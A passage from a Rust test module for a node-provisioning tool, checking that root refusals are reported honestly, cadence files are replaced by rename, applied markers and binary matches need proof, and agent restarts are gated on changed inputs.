        let c = crate::commands::cluster_verify::with_node_root_refusals(
            crate::commands::cluster_verify::ok("legacy lanes", "0 uses"),
            &[("host6".into(), Some(0), m)],
        );
        assert!(c.detail.contains("host6 (noo-cli, noo-hostd)"), "{}", c.detail);
    }

    /// Item 1, the call sites: "CLI updated" only when root's copy was
    /// written, and every refusal path of the CLI and the helper is recorded.
    #[test]
    fn every_root_refusal_is_recorded_and_success_is_claimed_only_on_success() {
        let f = body("darwin_apply");
        let claim = f.find(r#"done("noo node fetch: CLI updated from the bundle")"#).unwrap();
        assert!(f[..claim].ends_with("if root_ok {\n            crate::ui::"), "CLI updated is printed outside `if root_ok`");
        assert!(f.contains(r#"note_root_refused("noo-cli")"#));
        assert_eq!(body("install_hostd").matches(r#"note_root_refused("noo-hostd")"#).count(), 2);
        let n = body("node_fetch");
        assert!(n.contains("apply_report_msg(&last_verified(), &refused)"));
        assert!(n.contains("ROOT_REFUSED_TAG"), "a failed apply drops the refusal");
        // A teardown reports what `tailscale logout` did.
        assert!(n.contains("teardown applied; {d}"));
        assert!(body("darwin_dismantle").contains("tailscale logout rc {rc}"));
        // The user's own copy failing is said, not swallowed.
        assert!(f.contains("the user's CLI ({}) was not updated"));
    }

    /// Item 2: the agent's directories are reclaimed on every root apply,
    /// not only at the tail of a hostd install that may be absent or refused.
    #[test]
    fn the_agent_dirs_are_reclaimed_whether_or_not_hostd_is_installed() {
        let f = body("darwin_apply");
        let hostd = f.find("install_hostd(hostd_bytes)").unwrap();
        let reclaim = f.find("if as_root {\n        reclaim_agent_dirs(user);\n    }").expect("reclaim is not gated on as_root alone");
        assert!(hostd < reclaim, "reclaim must follow hostd's install, which creates the spool");
        assert!(!body("install_hostd").contains("claim_agent_dirs"));
        assert!(body("reclaim_agent_dirs").contains("claim_agent_dirs(Path::new(AGENT_STATE_DIR), uid, gid, true)"));
    }

    /// Item 3: the cadence files are written by rename, so a copy the user
    /// cannot write (root's, left by v0.2.103) is replaced, not kept.
    #[test]
    fn a_cadence_file_the_user_cannot_write_is_replaced() {
        let d = scratch("cadence");
        let p = d.join("expect-bundle");
        std::fs::write(&p, "3\n").unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o444)).unwrap();
        set_cadence(&p, "10\n");
        assert_eq!(std::fs::read_to_string(&p).unwrap(), "10\n");
        let n = body("node_fetch");
        for bare in ["std::fs::write(&expect", "std::fs::write(&state"] {
            assert!(!n.contains(bare), "a cadence file is written in place again: {bare}");
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Item 3 with a real root-owned leftover, replaced by the LOWERED poll.
    #[test]
    fn root_only_a_root_owned_cadence_file_is_replaced_by_the_lowered_poll() {
        if !require_root("root_only_a_root_owned_cadence_file_is_replaced_by_the_lowered_poll") {
            return;
        }
        let d = scratch("cadence-root");
        std::os::unix::fs::chown(&d, Some(65534), Some(65534)).unwrap();
        let p = d.join("fetch-state");
        std::fs::write(&p, "7\n").unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o600)).unwrap();
        let code = in_own_process("cadence", &p);
        let owner = std::fs::metadata(&p).map(|m| m.uid()).unwrap_or(0);
        let _ = std::fs::remove_dir_all(&d);
        assert_eq!(code, 0, "child failed step {code} (11: the lowered poll could write root's file in place; 12: it was not replaced)");
        assert_eq!(owner, 65534, "the replaced file is the user's");
    }

    /// Item 4: root's marker decides; without one, the user's old marker
    /// may only SKIP (and seed root's), never cause an apply.
    #[test]
    fn the_pre_move_marker_only_skips_and_seeds_roots() {
        let (a, b) = ("a".repeat(64), "b".repeat(64));
        assert_eq!(already_applied(Some(&a), None, &a), (true, false));
        assert_eq!(already_applied(Some(&a), Some(&b), &b), (false, false), "root's marker decides once it exists");
        assert_eq!(already_applied(None, Some(&a), &a), (true, true), "upgrade: skip and seed root's marker");
        assert_eq!(already_applied(None, Some(&b), &a), (false, false));
        assert_eq!(already_applied(None, None, &a), (false, false));
        let n = body("node_fetch");
        assert!(n.contains("let user_seen = if as_root && last_seen.is_none()"));
        let skip = n.find("if skip {").unwrap();
        assert!(n[skip..].find("record_last(&sum)").unwrap() < n[skip..].find("return Ok(0)").unwrap());
    }

    #[test]
    fn a_stage_is_always_fresh_and_private() {
        let d = scratch("stage");
        let s = private_stage_dir_in(&d, "x").unwrap();
        assert_eq!(std::fs::metadata(&s).unwrap().mode() & 0o777, 0o700);
        let _ = std::fs::remove_dir_all(&d);
    }

    // ── a restage of bytes the node already runs ───────────────────────

    #[test]
    fn installed_matches_needs_positive_proof() {
        use std::os::unix::fs::PermissionsExt;
        let d = scratch("unchanged-bytes");
        let f = d.join("noo-node-agent");
        // First install: nothing on disk.
        assert!(!installed_matches(&f, b"v1", 0o755), "an absent file is not a match");
        std::fs::write(&f, b"v1").unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(installed_matches(&f, b"v1", 0o755));
        assert!(!installed_matches(&f, b"v2", 0o755), "different bytes install");
        assert!(!installed_matches(&f, b"v1", 0o700), "same bytes at another mode install");
        assert!(!installed_matches(&f, b"", 0o755), "an empty payload is never a match");
        std::fs::write(&f, b"").unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(!installed_matches(&f, b"v1", 0o755), "an empty installed file is installed over");
        assert!(!installed_matches(&d, b"v1", 0o755), "a directory is not a binary");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn unchanged_binaries_ride_the_report_as_a_distinct_token() {
        let m = with_binary_summary("applied v".into(), &["agent-binary=unchanged".into(), "hostd-binary".into()], &["agent-binary=ab".into()]);
        assert_eq!(m, "applied v applied: agent-binary=unchanged hostd-binary binary-sha: agent-binary=ab");
        assert_eq!(with_binary_summary("applied v".into(), &[], &[]), "applied v", "no binary, message unchanged");
        // A bundle that carried no binary still states the vendor CLIs the node
        // has, so the controller's proof outlives it (guards the empty-tokens arm).
        let only = with_binary_summary("applied v".into(), &[], &["vendor/codex=ab".into()]);
        assert_eq!(only, "applied v binary-sha: vendor/codex=ab");
        let with = with_installed_vendor_shas(vec!["agent-binary=ab".into()], Path::new("/nonexistent-base"));
        assert_eq!(with, ["agent-binary=ab"], "no vendor tree states nothing");
        // The controller's whole-token lookup: `=unchanged` is NOT "installed".
        assert!(!crate::commands::provision::applier_applied(&m, "agent-binary"));
        assert!(crate::commands::provision::applier_applied(&m, "agent-binary=unchanged"));
        assert!(crate::commands::provision::applier_applied(&m, "hostd-binary"));
        // The root-refusal tag still parses when both are present.
        let both = with_binary_summary(apply_report_msg("v", &["noo-cli".into()]), &["cli-binary".into()], &[]);
        assert!(both.contains(&format!("{ROOT_REFUSED_TAG} noo-cli")));
    }

    #[test]
    fn the_agent_inputs_fingerprint_moves_only_with_what_the_agent_loads() {
        let d = scratch("agent-inputs");
        let base = d.join("noomesh");
        for sub in ["pki", "bin", "secrets"] {
            std::fs::create_dir_all(base.join(sub)).unwrap();
        }
        let plist = d.join("agent.plist");
        std::fs::write(&plist, "p").unwrap();
        std::fs::write(base.join("agent.env"), "A=1\n").unwrap();
        std::fs::write(base.join("bin/noo-node-agent"), "bin1").unwrap();
        let a = agent_inputs_fingerprint(&base, &plist);
        assert_eq!(a, agent_inputs_fingerprint(&base, &plist), "stable");
        // Rewriting identical bytes (what a restage does) changes nothing.
        std::fs::write(base.join("agent.env"), "A=1\n").unwrap();
        assert_eq!(a, agent_inputs_fingerprint(&base, &plist));
        // Files the agent does not load do not count.
        std::fs::write(base.join("harness.env"), "H=1").unwrap();
        std::fs::write(base.join("bin/noo-gateway"), "gw").unwrap();
        assert_eq!(a, agent_inputs_fingerprint(&base, &plist));
        for (rel, body) in [("agent.env", "A=2\n"), ("bin/noo-node-agent", "bin2"), ("secrets/tok", "t"), ("pki/svc-vllm.crt", "c")] {
            let before = agent_inputs_fingerprint(&base, &plist);
            std::fs::write(base.join(rel), body).unwrap();
            assert_ne!(before, agent_inputs_fingerprint(&base, &plist), "{rel} must move the digest");
        }
        let before = agent_inputs_fingerprint(&base, &plist);
        std::fs::write(&plist, "p2").unwrap();
        assert_ne!(before, agent_inputs_fingerprint(&base, &plist), "the plist moves it");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn the_agent_restart_is_gated_on_proof_and_a_loaded_daemon() {
        let f = body("darwin_apply");
        let gate = f.find("inputs_before == inputs_after").expect("restart gate");
        assert!(f[gate..].contains(r#"launchctl(&["print", &target]).0 == 0"#), "skip needs the daemon loaded");
        assert!(gate < f.find(r#"launchctl(&["bootout", &target])"#).unwrap());
        assert!(f.contains(r#"inst_bin("agent-binary""#) && f.contains(r#"inst_bin("harness-binary""#));
        assert!(f.contains(r#"note_binary("hostd-binary", true"#) && f.contains(r#"note_binary("cli-binary", true"#));
    }
}
